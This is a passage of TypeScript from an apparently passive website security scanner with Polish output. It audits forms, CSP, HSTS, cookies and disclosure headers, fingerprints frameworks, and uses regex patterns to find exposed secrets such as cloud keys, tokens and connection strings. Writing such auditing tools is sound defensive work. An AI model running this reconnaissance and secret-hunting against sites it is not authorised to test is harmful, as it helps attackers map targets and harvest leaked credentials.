    // SRI: cross-origin script/link without integrity attribute
    for (const el of Array.from(parsedHtml.querySelectorAll("script[src], link[rel='stylesheet'][href], link[rel='preload'][href]"))) {
      const ref = el.getAttribute("src") || el.getAttribute("href") || "";
      if (!ref) continue;
      const abs = absolute(ref);
      if (!abs) continue;
      const integrity = el.getAttribute("integrity");
      if (!isInternalUrl(abs) && !integrity) {
        try {
          const host = new URL(abs).hostname;
          if (!sriIssues.includes(host)) sriIssues.push(host);
        } catch { /* ignore */ }
      }
    }
    // Mixed content: HTTP subresources on an HTTPS page
    const insecureRefs = uniq([...pageInfo.assets, ...resolvedLinks].filter(u => /^http:\/\//i.test(u)));
    if (insecureRefs.length) mixedContent.push(...insecureRefs.slice(0, 20));
    // Forms: method, action, hidden/CSRF heuristics
    const formEls = Array.from(parsedHtml.querySelectorAll("form"));
    formEls.slice(0, 20).forEach((form, idx) => {
      const method = (form.getAttribute("method") || "GET").toUpperCase();
      const action = form.getAttribute("action") || "";
      const inputNames = Array.from(form.querySelectorAll("input, textarea, select")).map(i => (i.getAttribute("name") || "").toLowerCase());
      const hiddenNames = Array.from(form.querySelectorAll('input[type="hidden"]')).map(i => (i.getAttribute("name") || "").toLowerCase());
      const hasPassword = form.querySelector('input[type="password" i]');
      const csrf = hiddenNames.filter(n => /csrf|xsrf|token|authenticity|nonce|_token|__requestverification/i.test(n));
      const bits = [`#${idx + 1} ${method} ${action || "(bez action — bieżący URL)"}`];
      if (hasPassword) bits.push("pole hasła");
      if (hiddenNames.length) bits.push(`hidden: ${hiddenNames.slice(0, 6).join(", ")}`);
      if (hasPassword && !csrf.length) bits.push("⚠️ brak widocznego tokenu CSRF w hidden");
      if (method === "GET" && hasPassword) bits.push("⚠️ formularz hasła wysyłany metodą GET — dane mogą trafić do logów/historii");
      if (/^http:\/\//i.test(action) && used.startsWith("https://")) bits.push("⚠️ action po HTTP");
      if (inputNames.some(n => /password|passwd|pwd/i.test(n)) && method === "GET") bits.push("hasło w query string");
      const actionAbs = action ? absolute(action) : "";
      if (actionAbs && !isInternalUrl(actionAbs)) {
        try {
          const actionHost = new URL(actionAbs).hostname.toLowerCase();
          bits.push(`⚠️ action kieruje do zewnętrznego hosta: ${actionHost}`);
          pageFindings.push(`Formularz #${idx + 1} (${hasPassword ? "z polem hasła" : method}) wysyła dane do zewnętrznego hosta: ${actionHost}${hasPassword ? " — ⚠️ szczególnie ryzykowne dla danych logowania" : ""}`);
        } catch { /* ignore */ }
      }
      formFindings.push(bits.join(" · "));
    });
    const baseHref = parsedHtml.querySelector("base[href]")?.getAttribute("href") || "";
    if (baseHref) {
      const absBase = absolute(baseHref);
      if (absBase && !isInternalUrl(absBase)) pageFindings.push(`Tag <base href> wskazuje zewnętrzny adres: ${absBase.slice(0, 160)} — może przekierowywać względne linki i formularze.`);
    }
    const blankUnsafe = Array.from(parsedHtml.querySelectorAll('a[target="_blank"]')).filter(a => !/noopener|noreferrer/i.test(a.getAttribute("rel") || ""));
    if (blankUnsafe.length) pageFindings.push(`${blankUnsafe.length} linków target="_blank" bez rel="noopener/noreferrer" — ryzyko reverse tabnabbing (udostępnienie window.opener).`);
    const iframeHosts = uniq(Array.from(parsedHtml.querySelectorAll("iframe[src]")).map(el => {
      const abs = absolute(el.getAttribute("src") || "");
      try { return abs && !isInternalUrl(abs) ? new URL(abs).hostname.toLowerCase() : ""; } catch { return ""; }
    }).filter(Boolean));
    if (iframeHosts.length) pageFindings.push(`Zewnętrzne iframe osadzają treści z: ${iframeHosts.slice(0, 10).join(", ")} — sprawdź zaufanie i politykę nagłówków (frame-src/CSP).`);
    const preconnectHosts = uniq(Array.from(parsedHtml.querySelectorAll('link[rel~="preconnect" i], link[rel~="dns-prefetch" i]')).map(el => {
      const abs = absolute(el.getAttribute("href") || "");
      try { return abs && !isInternalUrl(abs) ? new URL(abs).hostname.toLowerCase() : ""; } catch { return ""; }
    }).filter(Boolean));
    if (preconnectHosts.length) pageFindings.push(`preconnect / dns-prefetch do zewnętrznych hostów (${preconnectHosts.length}): ${preconnectHosts.slice(0, 12).join(", ")} — ujawnia zależności frontendu i dostawców.`);
    const passwordInputs = Array.from(parsedHtml.querySelectorAll('input[type="password" i]'));
    const autocompleteOn = passwordInputs.filter(i => (i.getAttribute("autocomplete") || "").toLowerCase() === "on").length;
    if (autocompleteOn) pageFindings.push(`${autocompleteOn} pól hasła ma autocomplete="on" — przeglądarka może zapisywać hasło; rozważ autocomplete="current-password" i odpowiednie polityki.`);
    const commentRe = /<!--([\s\S]*?)-->/g;
    let cm: RegExpExecArray | null;
    while ((cm = commentRe.exec(pageBody)) && pageInfo.comments.length < 12) {
      const text = cm[1].replace(/\s+/g, " ").trim();
      if (text.length >= 6 && text.length <= 400 && /todo|fixme|hack|xxx|internal|staging|debug|admin|password|api|dev\b|remove|secret|token/i.test(text)) pageInfo.comments.push(text);
    }
    const emailRe = /[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}/gi;
    pageInfo.emails = uniq((pageBody.match(emailRe) || []).map(e => e.toLowerCase())).filter(e => !/\.(png|jpe?g|gif|svg|webp|css|js)$/i.test(e)).slice(0, 20);
    const endpointSet = new Set<string>();
    for (const m of pageBody.matchAll(/(?:fetch|axios\.(?:get|post|put|delete)|\.open)\s*\(\s*["'`]([^"'`\s]{2,200})["'`]/gi)) endpointSet.add(m[1]);
    for (const m of pageBody.matchAll(/["'`](\/(?:api|v\d|graphql|rest|admin|internal|auth|oauth|upload|download)\/[^"'`\s<>]{0,160})["'`]/gi)) endpointSet.add(m[1]);
    pageInfo.endpoints = Array.from(endpointSet).slice(0, 40);
    pageInfo.headings = uniq(Array.from(parsedHtml.querySelectorAll("h1, h2, h3")).map(el => (el.textContent || "").replace(/\s+/g, " ").trim()).filter(Boolean)).slice(0, 20);
    pageInfo.metaAuthor = metaMap.get("author") || metaMap.get("publisher");
    pageInfo.metaRefresh = metaMap.get("refresh") || undefined;
    pageInfo.manifest = parsedHtml.querySelector('link[rel="manifest"]')?.getAttribute("href") || undefined;
    pageInfo.inlineScripts = Array.from(parsedHtml.querySelectorAll("script")).filter(s => !s.getAttribute("src") && (s.textContent || "").trim().length > 0).length;
    pageInfo.eventHandlers = Array.from(parsedHtml.querySelectorAll("*")).filter(el => Array.from(el.attributes).some(a => /^on[a-z]+$/i.test(a.name))).length;
    const allInputs = Array.from(parsedHtml.querySelectorAll("input, textarea, select"));
    pageInfo.inputs = allInputs.length;
    pageInfo.hiddenInputs = uniq(Array.from(parsedHtml.querySelectorAll('input[type="hidden"]')).map(i => i.getAttribute("name") || "").filter(Boolean)).slice(0, 30);
    const jsonLdTypes: string[] = [];
    for (const script of Array.from(parsedHtml.querySelectorAll('script[type="application/ld+json"]'))) {
      try {
        const parsed = JSON.parse(script.textContent || "");
        const items = Array.isArray(parsed) ? parsed : [parsed];
        for (const item of items) {
          const t = item?.["@type"];
          if (Array.isArray(t)) jsonLdTypes.push(...t.map(String));
          else if (t) jsonLdTypes.push(String(t));
        }
      } catch { /* malformed JSON-LD */ }
    }
    pageInfo.jsonLdTypes = uniq(jsonLdTypes).slice(0, 20);
    const extScriptHosts = new Set<string>();
    for (const s of Array.from(parsedHtml.querySelectorAll("script[src]"))) {
      const src = s.getAttribute("src") || "";
      const abs = absolute(src);
      if (!abs) continue;
      try {
        const u = new URL(abs);
        if (!isInternalUrl(abs)) extScriptHosts.add(u.hostname.toLowerCase());
      } catch { /* ignore */ }
    }
    pageInfo.externalScriptHosts = Array.from(extScriptHosts).sort().slice(0, 30);
    const sourceMaps = uniq(pageBody.match(/sourceMappingURL=([^\s*"']+)/g) || []).slice(0, 15);
    pageInfo.sourceMaps = sourceMaps;
    const secretPatterns: Array<[RegExp, string]> = [
      [/AKIA[0-9A-Z]{16}/g, "AWS Access Key ID"],
      [/ASIA[0-9A-Z]{16}/g, "AWS STS Access Key ID"],
      [/AIza[0-9A-Za-z_-]{35}/g, "Google API key"],
      [/gh[pousr]_[A-Za-z0-9]{36,}/g, "GitHub token"],
      [/xox[baprs]-[A-Za-z0-9-]{10,}/g, "Slack token"],
      [/sk_live_[0-9A-Za-z]{16,}/g, "Stripe live secret key"],
      [/sk_test_[0-9A-Za-z]{16,}/g, "Stripe test secret key"],
      [/eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}/g, "JWT token"],
      [/-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----/g, "klucz prywatny"],
      [/mongodb(?:\+srv)?:\/\/[^\s"'<>]{10,}/gi, "connection string MongoDB"],
      [/postgres(?:ql)?:\/\/[^\s"'<>]{10,}/gi, "connection string PostgreSQL"],
      [/mysql:\/\/[^\s"'<>]{10,}/gi, "connection string MySQL"],
      [/redis:\/\/[^\s"'<>]{8,}/gi, "connection string Redis"],
    ];
    for (const [re, label] of secretPatterns) {
      for (const match of pageBody.matchAll(re)) {
        const value = String(match[0]);
        if (htmlSecrets.length >= 20) break;
        htmlSecrets.push(`${label}: ${maskSecret(value)}`);
      }
    }
    const genericSecret = /(?:api[_-]?key|secret[_-]?key|access[_-]?token|auth[_-]?token|client[_-]?secret|password)\s*[:=]\s*["'`]([A-Za-z0-9_\-./+]{12,})["'`]/gi;
    for (const match of pageBody.matchAll(genericSecret)) {
      if (htmlSecrets.length >= 25) break;
      const token = String(match[1] || "");
      if (htmlSecrets.some(s => s.includes(maskSecret(token)))) continue;
      htmlSecrets.push(`potencjalny sekret w kodzie (${match[0].split(/[:=]/)[0].trim()}): ${maskSecret(token)}`);
    }
    const assetRefs = pageInfo.assets.join("\n");
    const fingerprintText = `${pageBody.slice(0, 65_536)}\n${assetRefs}`;
    const htmlFingerprints: Array<[RegExp, string, string, RegExp?]> = [
      [/wp-content|wp-includes|wp-json/i, "WordPress", "CMS"],
      [/drupal\.settings|\/sites\/(?:default|all)\/(?:modules|themes)\//i, "Drupal", "CMS"],
      [/cdn\.shopify\.com|Shopify\.theme/i, "Shopify", "Platforma e-commerce"],
      [/\/_next\/static\//i, "Next.js", "Framework JS"], [/\/_nuxt\//i, "Nuxt", "Framework JS"],
      [/\/jquery(?:-|\/)(\d+(?:\.\d+){0,2})[^/]*\.js/i, "jQuery", "Biblioteka JS", /\/jquery(?:-|\/)(\d+(?:\.\d+){0,2})/i],
      [/\/bootstrap(?:-|\/)(\d+(?:\.\d+){0,2})[^/]*\.(?:js|css)/i, "Bootstrap", "Biblioteka CSS", /\/bootstrap(?:-|\/)(\d+(?:\.\d+){0,2})/i],
      [/\/angular(?:\.min)?\.js/i, "Angular", "Framework JS"], [/\/vue(?:\.runtime)?(?:\.global)?(?:\.prod)?(?:\.min)?\.js/i, "Vue.js", "Framework JS"],
      [/react-dom(?:\.production)?(?:\.min)?\.js/i, "React", "Framework JS"],
      [/\/bootstrap(?:\.min)?\.(?:js|css)/i, "Bootstrap", "Biblioteka CSS"],
      [/\/@vite\/client|vite\/modulepreload/i, "Vite", "Narzędzie frontend"], [/astro-island|astro\/components/i, "Astro", "Framework JS"],
      [/___gatsby|\/page-data\//i, "Gatsby", "Framework JS"], [/webpackChunk|webpackJsonp/i, "Webpack", "Narzędzie frontend"],
      [/data-sveltekit|sveltekit/i, "SvelteKit", "Framework JS"],
      [/googletagmanager\.com|GTM-[A-Z0-9]{4,}/i, "Google Tag Manager", "Analityka / tag manager"],
      [/google-analytics\.com|gtag\(['"]config|ga\(['"]create/i, "Google Analytics", "Analityka"],
      [/googlesyndication|adsbygoogle/i, "Google AdSense", "Reklama"],
      [/facebook\.net\/.*fbevents|fbq\(/i, "Meta Pixel", "Analityka"],
      [/hotjar|_hjSettings/i, "Hotjar", "Analityka"],
      [/clarity\.ms/i, "Microsoft Clarity", "Analityka"],
      [/sentry\.io|Sentry\.init/i, "Sentry", "Monitoring błędów"],
      [/datadoghq|DD_RUM/i, "Datadog RUM", "Monitoring"],
      [/js\.stripe\.com|stripe\.com\/v3/i, "Stripe", "Płatności"],
      [/paypal\.com\/sdk/i, "PayPal", "Płatności"],
      [/recaptcha|gstatic\.com\/recaptcha/i, "Google reCAPTCHA", "Ochrona formularzy"],
      [/hcaptcha\.com/i, "hCaptcha", "Ochrona formularzy"],
      [/tailwind/i, "Tailwind CSS", "Biblioteka CSS"],
      [/alpinejs|Alpine\./i, "Alpine.js", "Framework JS"],
      [/htmx\.org|hx-get=/i, "htmx", "Biblioteka JS"],
      [/lit-element|lit-html/i, "Lit", "Framework JS"],
      [/ember(?:\.min)?\.js|\/ember\//i, "Ember.js", "Framework JS"],
      [/backbone(?:\.min)?\.js/i, "Backbone.js", "Framework JS"],
      [/moment(?:\.min)?\.js/i, "Moment.js", "Biblioteka JS"],
      [/lodash(?:\.min)?\.js/i, "Lodash", "Biblioteka JS"],
      [/d3(?:\.min)?\.js/i, "D3.js", "Wizualizacja"],
      [/three(?:\.min)?\.js/i, "Three.js", "Wizualizacja"],
      [/chart(?:\.min)?\.js|Chart\.js/i, "Chart.js", "Wizualizacja"],
      [/magento/i, "Magento", "Platforma e-commerce"], [/prestashop/i, "PrestaShop", "Platforma e-commerce"],
      [/woocommerce/i, "WooCommerce", "Platforma e-commerce"], [/joomla/i, "Joomla", "CMS"],
      [/typo3/i, "TYPO3", "CMS"], [/craftcms/i, "Craft CMS", "CMS"],
      [/contentful/i, "Contentful", "CMS / headless"], [/sanity\.io/i, "Sanity", "CMS / headless"],
      [/strapi/i, "Strapi", "CMS / headless"],
      [/fonts\.googleapis|fonts\.gstatic/i, "Google Fonts", "Zasoby"],
      [/fontawesome|font-awesome/i, "Font Awesome", "Zasoby"],
    ];
    for (const [pattern, name, category, versionPattern] of htmlFingerprints) {
      const match = versionPattern?.exec(fingerprintText);
      if (pattern.test(fingerprintText)) addTech(facts, { name, version: extractVersion(match?.[1]), category, source: "HTML · metadane / ścieżka zasobu" });
    }
  }
  facts.pageInfo = pageInfo;
  if (pageBody.trim()) facts.rootHtmlSig = pageBody.trim().slice(0, 400);
  facts.internalLinks = pageInfo.internalLinks;
  facts.externalLinks = pageInfo.externalLinks;
  facts.htmlEmails = pageInfo.emails;
  facts.sriIssues = sriIssues.length ? sriIssues.slice(0, 20) : undefined;
  facts.mixedContent = mixedContent.length ? uniq(mixedContent) : undefined;
  facts.formFindings = formFindings.length ? formFindings : undefined;
  facts.htmlSecrets = htmlSecrets.length ? uniq(htmlSecrets) : undefined;
  facts.pageFindings = pageFindings.length ? uniq(pageFindings) : undefined;
  const metaExtra = [
    pageInfo.metaAuthor && `author: ${pageInfo.metaAuthor}`,
    pageInfo.metaRefresh && `meta refresh: ${pageInfo.metaRefresh}`,
    pageInfo.manifest && `manifest: ${pageInfo.manifest}`,
    pageInfo.jsonLdTypes?.length && `JSON-LD: ${pageInfo.jsonLdTypes.join(", ")}`,
    pageInfo.inlineScripts ? `skrypty inline: ${pageInfo.inlineScripts}` : "",
    pageInfo.eventHandlers ? `atrybuty on* (inline event handlers): ${pageInfo.eventHandlers}` : "",
  ].filter(Boolean) as string[];
  facts.htmlMetaExtra = metaExtra.length ? metaExtra : undefined;
  const cacheControl = values("cache-control").join(" · ");
  facts.cacheControl = cacheControl || undefined;
  const xRobots = values("x-robots-tag").join(" · ");
  facts.xRobotsTag = xRobots || undefined;
  const reportingHeaders = [
    first("expect-ct") && `Expect-CT: ${first("expect-ct")}`,
    first("nel") && `NEL: ${first("nel")}`,
    first("report-to") && `Report-To: ${first("report-to")}`,
    first("reporting-endpoints") && `Reporting-Endpoints: ${first("reporting-endpoints")}`,
  ].filter(Boolean) as string[];
  facts.reportingHeaders = reportingHeaders.length ? reportingHeaders : undefined;
  const charset = /charset=([\w-]+)/i.exec(contentType)?.[1] || /<meta[^>]+charset=["']?([\w-]+)/i.exec(pageBody.slice(0, 4000))?.[1];
  if (charset) facts.charset = charset.toLowerCase();
  const compression = first("content-encoding");
  if (compression) facts.compression = compression;
  if (pageInfo.passwordForms > 0 && !/no-store|private/i.test(cacheControl)) {
    facts.passwordFormCacheIssue = `Strona zawiera ${pageInfo.passwordForms} pole(a) hasła, a Cache-Control nie zawiera no-store/private${cacheControl ? ` (${cacheControl})` : " (brak nagłówka)"}. Współdzielone proxy lub przeglądarka mogą zapisać odpowiedź.`;
  }
  const raw = [finalStatus, ...Object.entries(headers).flatMap(([key, vals]) => vals.map(value => `${key}: ${value}`))].join("\n");
  const server = values("server").join(" · ");
  const powered = values("x-powered-by").join(" · ");
  if (server) facts.serverHeader = mergeSignal(facts.serverHeader, server);
  if (powered) facts.poweredBy = mergeSignal(facts.poweredBy, powered);
  for (const [header, re, name, category] of HEADER_TECH) for (const value of values(header)) {
    const match = re.exec(value);
    if (match) addTech(facts, { name, version: extractVersion(match[1]), category: category || "Technologia", source: `${header}: ${value}` });
  }
  for (const value of values("alt-svc")) {
    if (/(?:^|[,\s])h3(?:-[\w.-]+)?\s*=/i.test(value)) addTech(facts, { name: "HTTP/3 (QUIC)", category: "Protokół", source: `alt-svc: ${value}` });
    if (/(?:^|[,\s])h2\s*=/i.test(value)) addTech(facts, { name: "HTTP/2", category: "Protokół", source: `alt-svc: ${value}` });
  }
  for (const value of [server, powered, ...values("via")]) if (value) {
    for (const product of matchProductVersion(value)) addTech(facts, { name: product.name, version: product.version, category: "Nagłówek HTTP", source: "Banner HTTP" });
  }
  const cookieFingerprints: Array<[RegExp, string, string]> = [
    [/^php(?:sess|ssid)/, "PHP", "Język / runtime"], [/^jsessionid/, "Java (Servlet)", "Aplikacja / Java"],
    [/^asp\.net_sessionid|^aspnet/, "ASP.NET", "Framework .NET"], [/^laravel_session|^xsrf-token$/, "Laravel", "Framework PHP"],
    [/^ci_session/, "CodeIgniter", "Framework PHP"], [/^wp-|wordpress/, "WordPress", "CMS"],
    [/^csrftoken|^django/, "Django", "Framework Python"], [/^_rails|_session_id/, "Ruby on Rails", "Framework Ruby"],
    [/^connect\.sid/, "Express.js", "Framework Node.js"], [/^_shopify|^shopify/, "Shopify", "Platforma e-commerce"],
    [/^_ga$|^_gid$|^_ga_|^__utma$|^__utmz$/, "Google Analytics", "Analityka"],
    [/^_gcl_au$/, "Google Ads", "Reklama / konwersje"], [/^__cf|^cf_clearance|^_cfuvid$/, "Cloudflare", "CDN / bot protection"],
    [/^ak_bmsc|^bm_sz|^bm_sv|^_abck$/, "Akamai", "CDN / bot protection"],
    [/^incap_ses|^visid_incap/, "Imperva Incapsula", "CDN / bot protection"],
    [/^awsalb/, "AWS Application Load Balancer", "Cloud / load balancer"],
    [/^datadome/, "DataDome", "CDN / bot protection"], [/^__ddg/, "DDoS-Guard", "CDN / bot protection"],
    [/^_fbp$|^_fbc$/, "Meta Pixel", "Analityka"], [/^_hjid$|^_hj/, "Hotjar", "Analityka"],
    [/^_clck$|^_clsk$|^clid$/, "Microsoft Clarity", "Analityka"],
    [/^ajs_/, "Segment", "Analityka"], [/^__stripe_|^stripe_/, "Stripe", "Płatności"],
    [/^_dd_s$|^dd_cookie/, "Datadog RUM", "Monitoring"], [/^sentry-/, "Sentry", "Monitoring błędów"],
    [/^hubspotutk$|^__hstc$|^__hssc$|^__hsfp$/, "HubSpot", "Marketing / CRM"],
    [/^intercom-/, "Intercom", "Obsługa klienta"], [/^_pinterest_/, "Pinterest", "Analityka"],
    [/^optanon/, "OneTrust", "Zgody cookies"], [/^cookieconsent$/, "Cookiebot", "Zgody cookies"],
  ];
  const cookieSummaries: string[] = [];
  const cookieIssues: string[] = [];
  for (const cookie of cookies) {
    const [pair = "", ...rawAttrs] = cookie.split(";");
    const name = pair.split("=", 1)[0].trim();
    const attrs = new Map<string, string>();
    for (const attr of rawAttrs) {
      const [key, ...rest] = attr.trim().split("=");
      if (key) attrs.set(key.toLowerCase(), rest.join("=").trim());
    }
    const secure = attrs.has("secure"), httpOnly = attrs.has("httponly");
    const sameSite = attrs.get("samesite");
    const shown = [secure && "Secure", httpOnly && "HttpOnly", sameSite && `SameSite=${sameSite}`, attrs.has("path") && `Path=${attrs.get("path")}`, attrs.has("domain") && `Domain=${attrs.get("domain")}`, attrs.has("max-age") && `Max-Age=${attrs.get("max-age")}`, attrs.has("expires") && `Expires=${attrs.get("expires")}`, attrs.has("partitioned") && "Partitioned", attrs.has("priority") && `Priority=${attrs.get("priority")}`].filter(Boolean);
    cookieSummaries.push(`${name || "(bez nazwy)"}${shown.length ? ` · ${shown.join("; ")}` : " · brak jawnych flag"}`);
    const problems: string[] = [];
    if (sameSite?.toLowerCase() === "none" && !secure) problems.push("SameSite=None wymaga Secure");
    if (/^__secure-/i.test(name) && !secure) problems.push("prefiks __Secure- wymaga Secure");
    if (/^__host-/i.test(name) && (!secure || attrs.get("path") !== "/" || attrs.has("domain"))) problems.push("prefiks __Host- wymaga Secure, Path=/ i braku Domain");
    if (/^__http-/i.test(name) && (!secure || !httpOnly)) problems.push("prefiks __Http- wymaga Secure i HttpOnly");
    if (/^__host-http-/i.test(name) && (!secure || !httpOnly || attrs.get("path") !== "/" || attrs.has("domain"))) problems.push("prefiks __Host-Http- wymaga Secure, HttpOnly, Path=/ i braku Domain");
    if (/(?:^|[_-])(?:session|auth|token|sid|jwt|remember)(?:$|[_-])/i.test(name) || /^(?:phpsessid|jsessionid|asp\.net_sessionid|connect\.sid)$/i.test(name)) {
      if (!secure) problems.push("cookie sesyjna bez Secure");
      if (!httpOnly) problems.push("cookie sesyjna bez HttpOnly");
    }
    if (problems.length) cookieIssues.push(`${name}: ${uniq(problems).join(", ")}`);
    for (const [pattern, tech, category] of cookieFingerprints) if (pattern.test(name.toLowerCase())) addTech(facts, { name: tech, category, source: `Nazwa cookie: ${name}` });
  }
  facts.cookieIssues = cookies.length ? cookieIssues.slice(0, 20) : undefined;

  const secureProbe = used.startsWith("https://");
  const valid: string[] = [], missing: string[] = [], headerIssues: string[] = [];
  const cspValues = values("content-security-policy").filter(value => value.trim());
  const cspReportValues = values("content-security-policy-report-only").filter(value => value.trim());
  const cspReport = cspReportValues[0];
  const cspDirectives = new Map<string, string[]>();
  for (const policy of cspValues) for (const [name, tokens] of parseCspPolicy(policy)) {
    cspDirectives.set(name, uniq([...(cspDirectives.get(name) || []), ...tokens]));
  }
  const cspTokens = Array.from(cspDirectives.values()).flat();
  const cspHas = (name: string) => cspDirectives.has(name);
  const headerNotes: string[] = [];
  if (cspValues.length) {
    valid.push("CSP");
    if (cspTokens.some(token => /^'unsafe-(?:inline|eval)'$/i.test(token))) headerIssues.push("CSP dopuszcza unsafe-inline lub unsafe-eval — ochrona przed wstrzyknięciem skryptów jest osłabiona.");
    if (cspDirectives.get("default-src")?.includes("*") || cspDirectives.get("script-src")?.includes("*")) headerIssues.push("CSP zawiera wildcard * w default-src lub script-src — polityka nie ogranicza źródeł skutecznie.");
    if (!cspHas("default-src") && !cspHas("script-src")) headerIssues.push("CSP nie definiuje default-src ani script-src — brak jasnej polityki domyślnej dla skryptów.");
    if (!cspHas("object-src") && !cspHas("default-src")) headerIssues.push("CSP nie blokuje object-src — osadzane obiekty (np. Flash/PDF) mogą pozostać dozwolone.");
    if (!cspHas("base-uri")) headerIssues.push("CSP nie ustawia base-uri — wstrzyknięty tag <base> może zmienić bazowy adres strony.");
    if (cspTokens.some(token => /^'strict-dynamic'$/i.test(token))) headerNotes.push("CSP używa 'strict-dynamic' — działa poprawnie tylko z nonce/hash; zweryfikuj kompletność polityki.");
    if (cspTokens.some(token => /^'nonce-|^'sha(?:256|384|512)-/i.test(token))) headerNotes.push("CSP zawiera nonce/hash — dobry sygnał, ale wymaga rotacji i spójnego wdrażania.");
    if (cspHas("upgrade-insecure-requests")) headerNotes.push("CSP wymusza upgrade-insecure-requests — zasoby HTTP są podnoszone do HTTPS.");
  } else missing.push("Content-Security-Policy");
  let hstsValue = "";
  if (!secureProbe) { /* HSTS is meaningful only on the HTTPS response. */ }
  else {
    hstsValue = first("strict-transport-security") || "";
    const maxAge = /(?:^|;)\s*max-age\s*=\s*(\d+)/i.exec(hstsValue || "");
    if (hstsValue && maxAge && Number(maxAge[1]) > 0) {
      valid.push("HSTS");
      const age = Number(maxAge[1]);
      if (age < 15_552_000) headerIssues.push(`HSTS ma krótki max-age (${age} s); zalecane jest co najmniej 15552000 s (180 dni).`);
      if (!/includeSubDomains/i.test(hstsValue)) headerIssues.push("HSTS nie zawiera includeSubDomains — subdomeny nie są objęte wymuszaniem HTTPS.");
      if (!/preload/i.test(hstsValue)) headerNotes.push("HSTS bez preload — domena nie kwalifikuje się do wbudowanej listy preload przeglądarek.");
    } else { missing.push("Strict-Transport-Security"); if (hstsValue) headerIssues.push("HSTS jest obecny, ale max-age nie jest poprawny lub wynosi 0."); }
  }
  const xfo = first("x-frame-options")?.trim().toLowerCase();
  const frameAncestors = cspValues.some(value => /(?:^|;)\s*frame-ancestors\b/i.test(value));
  if (frameAncestors || xfo === "deny" || xfo === "sameorigin") valid.push("Ochrona przed osadzaniem (frame-ancestors / X-Frame-Options)");
  else missing.push("Ochrona przed osadzaniem (frame-ancestors / X-Frame-Options)");
  if (first("x-frame-options") && !["deny", "sameorigin"].includes(xfo || "") && !frameAncestors) headerIssues.push("X-Frame-Options ma nierozpoznaną wartość.");
  if (/^nosniff$/i.test(first("x-content-type-options")?.trim() || "")) valid.push("X-Content-Type-Options"); else missing.push("X-Content-Type-Options");
  const referrer = first("referrer-policy")?.split(",").pop()?.trim().toLowerCase();
  if (["no-referrer", "no-referrer-when-downgrade", "origin", "origin-when-cross-origin", "same-origin", "strict-origin", "strict-origin-when-cross-origin", "unsafe-url"].includes(referrer || "")) {
    valid.push("Referrer-Policy"); if (referrer === "unsafe-url") headerIssues.push("Referrer-Policy=unsafe-url może ujawniać pełny adres strony w nagłówku Referer.");
  } else missing.push("Referrer-Policy");
  const permissionsPolicy = first("permissions-policy")?.trim() || "";
  const permissionsFeatures: string[] = [];
  if (permissionsPolicy) {
    valid.push("Permissions-Policy");
    for (const entry of permissionsPolicy.split(",")) {
      const [name, ...valuesList] = entry.trim().split(/\s*=\s*/);
      if (!name) continue;
      const allow = valuesList.join("=").trim();
      permissionsFeatures.push(`${name}=${allow || "(brak wartości)"}${allow === "()" ? " · zablokowane" : ""}`);
    }
    if (!permissionsFeatures.length) headerNotes.push("Permissions-Policy jest obecny, ale nie udało się sparsować żadnej dyrektywy.");
  } else missing.push("Permissions-Policy");
  const policyHeaders: Array<[string, string, RegExp]> = [
    ["cross-origin-opener-policy", "COOP", /^(same-origin|same-origin-allow-popups)$/i],
    ["cross-origin-embedder-policy", "COEP", /^(require-corp|credentialless)$/i],
    ["cross-origin-resource-policy", "CORP", /^(same-origin|same-site|cross-origin)$/i],
  ];
  for (const [key, label, pattern] of policyHeaders) {
    const value = first(key)?.trim();
    if (value && pattern.test(value)) valid.push(label);
    else {
      missing.push(label);
      if (value?.toLowerCase() === "unsafe-none") headerIssues.push(`${label}=unsafe-none nie włącza izolacji między źródłami.`);
    }
  }
  if (cspReport) headerNotes.push("Content-Security-Policy-Report-Only tylko raportuje naruszenia — nie egzekwuje reguł.");
  const infoDisclosure: string[] = [];
  const disclosureHeaders: Array<[string, string]> = [
    ["server", "banner oprogramowania serwera"],
    ["x-powered-by", "technologia/framework aplikacji"],
    ["x-aspnet-version", "wersja ASP.NET"],
    ["x-aspnetmvc-version", "wersja ASP.NET MVC"],
    ["x-generator", "generator treści"],
    ["x-drupal-cache", "Drupal — cache"],
    ["x-drupal-dynamic-cache", "Drupal — cache dynamiczny"],
    ["x-runtime", "czas wykonania (Ruby / framework)"],
    ["x-rack-cache", "Rack (Ruby) — cache"],
    ["x-version", "wersja aplikacji"],
    ["x-backend-server", "nazwa hosta backendu"],
    ["x-served-by", "host serwera (Fastly / Varnish)"],
    ["x-varnish", "Varnish — identyfikator"],
    ["x-turbo-charged-by", "Turbo (Ruby)"],
    ["x-litespeed-cache", "LiteSpeed — cache"],
    ["x-fastcgi-cache", "FastCGI — cache"],
    ["x-debug-token", "token debugowania Symfony"],
    ["x-debug-token-link", "link profilera Symfony"],
    ["x-symfony-cache", "Symfony — cache"],
    ["x-ms-request-id", "Azure / IIS — identyfikator żądania"],
    ["x-azure-ref", "Azure Front Door"],
    ["x-amz-cf-id", "AWS CloudFront"],
    ["x-amz-request-id", "AWS S3 / API"],
    ["x-envoy-upstream-service-time", "Envoy — czas backendu"],
    ["x-proxy-cache", "proxy — cache"],
    ["x-cache", "cache — trafienia"],
    ["via", "pośrednik / proxy"],
  ];
  for (const [key, label] of disclosureHeaders) {
    const value = first(key)?.trim();
    if (!value) continue;
    infoDisclosure.push(`${key}: ${value.slice(0, 240)} — ${label}`);
  }
  const internalRe = /\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|127\.\d{1,3}\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|[a-z0-9-]+\.(?:internal|local|lan|corp|intranet))\b/i;
  const internalHits = uniq(Object.entries(headers).flatMap(([key, vals]) => vals.map(v => { const m = internalRe.exec(v); return m ? `${key}: ${v.slice(0, 160)}` : ""; }).filter(Boolean)));
  if (internalHits.length) infoDisclosure.push(...internalHits.map(hit => `${hit} — ⚠️ możliwe ujawnienie adresu wewnętrznego`));
  const versionExposed = ["server", "x-powered-by", "x-aspnet-version", "x-generator"].filter(key => /\d+\.\d+/.test(first(key) || ""));
  const corsIssues: string[] = [];
  const acao = first("access-control-allow-origin")?.trim();
  const acac = first("access-control-allow-credentials")?.trim();
  const acam = first("access-control-allow-methods")?.trim();
  const acah = first("access-control-allow-headers")?.trim();
